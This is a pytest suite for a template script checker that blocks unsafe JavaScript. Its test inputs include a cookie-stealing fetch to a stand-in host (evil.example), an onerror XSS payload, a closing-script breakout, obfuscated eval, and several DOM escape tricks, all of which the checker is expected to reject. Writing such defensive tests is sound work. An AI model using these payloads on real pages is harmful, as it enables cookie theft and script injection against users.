"""template-code-checks e2e, task 02 (docs/tasks/template-code-checks/02-script-checker.md).

The script checker is a pure module with no UI of its own, so these tests run the real module
(src/server/templates/script-check.ts, `checkScript`) under Node through tsx and assert on the returned
errors. One test per scenario of US-template-code-checks-2 (2.1 to 2.18).

The Save button and the inline field error do not exist yet (wiring is a later task of this feature). The
scenario tests assert the checker result that Save will show; test_US_2_save_ui_parts_blocked records the
UI half as BLOCKED.
"""
import json
import re

import pytest

from helpers import ROOT, run

SPEC = ROOT / "docs" / "features" / "template-code-checks.md"
TSX = ROOT / "node_modules" / ".bin" / "tsx"

_SCRIPT = r"""
import { checkScript } from '%s'
const input = JSON.parse(process.argv[2])
console.log(JSON.stringify(checkScript(input.src)))
"""


@pytest.fixture(scope="module")
def check(tmp_path_factory):
    if not TSX.exists():
        pytest.skip("BLOCKED: node_modules missing (run pnpm install)")
    d = tmp_path_factory.mktemp("script")
    script = d / "run.mts"
    script.write_text(_SCRIPT % (ROOT / "src/server/templates/script-check.ts").as_posix())

    def go(src):
        r = run([str(TSX), str(script), json.dumps({"src": src})])
        assert r.returncode == 0, r.stderr
        return json.loads(r.stdout)

    return go


def _errors(result):
    assert result["ok"] is False, f"expected the script to be rejected, got {result}"
    return result["errors"]


def _messages(result):
    return [e["message"] for e in _errors(result)]


def test_US_2_1_safe_script_has_no_error(check):
    """US-template-code-checks-2.1: classList and createElement of an allowed tag pass."""
    assert check("root.classList.add('ready'); root.appendChild(document.createElement('span'))") == {"ok": True}


def test_US_2_2_fetch_and_cookie_are_listed(check):
    """US-template-code-checks-2.2"""
    msgs = _messages(check("fetch('https://evil.example?c=' + document.cookie)"))
    assert "fetch is not allowed" in msgs
    assert "cookie is not allowed" in msgs


def test_US_2_3_window_computed_eval_is_rejected(check):
    """US-template-code-checks-2.3"""
    assert "window is not allowed" in _messages(check("window['ev'+'al']('1')"))


def test_US_2_4_location_is_rejected(check):
    """US-template-code-checks-2.4"""
    assert "location is not allowed" in _messages(check("location.href = 'https://evil.example'"))


def test_US_2_5_document_query_selector_points_to_root(check):
    """US-template-code-checks-2.5"""
    assert "document.querySelector is not allowed; use root.querySelector" in _messages(check("document.querySelector('.other')"))


def test_US_2_6_owner_document_is_rejected(check):
    """US-template-code-checks-2.6"""
    assert "ownerDocument is not allowed" in _messages(check("root.ownerDocument.body.remove()"))


def test_US_2_7_string_timer_argument_is_rejected(check):
    """US-template-code-checks-2.7"""
    assert "setTimeout needs a function, not a string" in _messages(check('setTimeout("alert(1)", 0)'))


def test_US_2_8_inner_html_is_rejected(check):
    """US-template-code-checks-2.8"""
    assert "innerHTML is not allowed" in _messages(check("root.innerHTML = '<img src=x onerror=alert(1)>'"))


def test_US_2_9_syntax_error_has_line_and_column(check):
    """US-template-code-checks-2.9"""
    errs = _errors(check("function ("))
    assert errs[0]["message"].startswith("Syntax error")
    assert isinstance(errs[0]["line"], int) and errs[0]["line"] >= 1
    assert isinstance(errs[0]["column"], int) and errs[0]["column"] >= 1


def test_US_2_9_wrapper_closing_script_is_a_syntax_error(check):
    """US-template-code-checks-2.9 (edge): a script that would close the wrapper fails to parse."""
    assert _messages(check("}); x(); (function(){"))[0].startswith("Syntax error")


def test_US_2_10_script_over_20_kb_is_rejected(check):
    """US-template-code-checks-2.10: 20 KB plus 1 byte fails; exactly 20 KB passes."""
    assert "Script must be 20 KB or less" in _messages(check("a" * (20 * 1024 + 1)))
    assert check("//" + "a" * (20 * 1024 - 2)) == {"ok": True}


@pytest.mark.parametrize("src", [
    "this.document.body.remove()",
    "setTimeout(function () { this.location = 'https://evil.example' }, 0)",
])
def test_US_2_11_this_is_rejected(check, src):
    """US-template-code-checks-2.11"""
    assert "this is not allowed; use root or a local variable" in _messages(check(src))


@pytest.mark.parametrize("src,expected", [
    ("root.parentElement.nextElementSibling.remove()", ["parentElement is not allowed", "nextElementSibling is not allowed"]),
    ("root.closest('section').previousElementSibling.textContent = ''", ["closest is not allowed", "previousElementSibling is not allowed"]),
])
def test_US_2_12_dom_walking_is_rejected(check, src, expected):
    """US-template-code-checks-2.12"""
    msgs = _messages(check(src))
    for m in expected:
        assert m in msgs


@pytest.mark.parametrize("src,expected", [
    ("root.addEventListener('click', e => e.view.location = 'https://evil.example')", "view is not allowed"),
    ("root.addEventListener('click', e => e.composedPath())", "composedPath is not allowed"),
])
def test_US_2_13_event_escape_routes_are_rejected(check, src, expected):
    """US-template-code-checks-2.13"""
    assert expected in _messages(check(src))


@pytest.mark.parametrize("src,expected", [
    ("root.querySelector('a').click()", "click is not allowed"),
    ("root.querySelector('a').href = 'https://evil.example'", "href is not allowed"),
])
def test_US_2_14_click_and_href_are_rejected(check, src, expected):
    """US-template-code-checks-2.14"""
    assert expected in _messages(check(src))


@pytest.mark.parametrize("src,expected", [
    ("root.style.position = 'fixed'", "style is not allowed; use classList"),
    ("root.setAttribute('style', 'position:fixed')", "setAttribute('style') is not allowed"),
])
def test_US_2_15_style_is_rejected(check, src, expected):
    """US-template-code-checks-2.15"""
    assert expected in _messages(check(src))


@pytest.mark.parametrize("src", ["document.createElement('style')", "document.createElement(tag)"])
def test_US_2_16_create_element_needs_allowed_literal_tag(check, src):
    """US-template-code-checks-2.16"""
    assert "createElement accepts only an allowed tag name as a literal" in _messages(check(src))


def test_US_2_17_closing_script_text_is_rejected(check):
    """US-template-code-checks-2.17"""
    assert "The text </script is not allowed in scripts" in _messages(check("const s = '</script><img src=x>'"))


def test_US_2_18_local_variable_named_location_is_not_flagged(check):
    """US-template-code-checks-2.18"""
    assert check("const location = 1; root.dataset.n = String(location)") == {"ok": True}


# ---- Coverage and BLOCKED checks ------------------------------------------------------------

def test_every_scenario_of_us_2_has_a_test():
    spec = SPEC.read_text()
    block = spec.split("**US-template-code-checks-2:")[1].split("**US-template-code-checks-3:")[0]
    scenarios = {int(n) for n in re.findall(r"^  (\d+)\. Given", block, re.M)}
    here = (ROOT / "e2e/template-code-checks/test_template_code_checks_task02_script_checker.py").read_text()
    covered = {int(m) for m in re.findall(r"def test_US_2_(\d+)_", here)}
    assert scenarios == set(range(1, 19))
    assert scenarios <= covered, f"scenarios without a test: {sorted(scenarios - covered)}"


def test_US_2_save_ui_parts_blocked():
    pytest.skip("BLOCKED: the Save button and the inline script field errors belong to the wiring and UI tasks of template-code-checks; each scenario test asserts the checker result they will show")
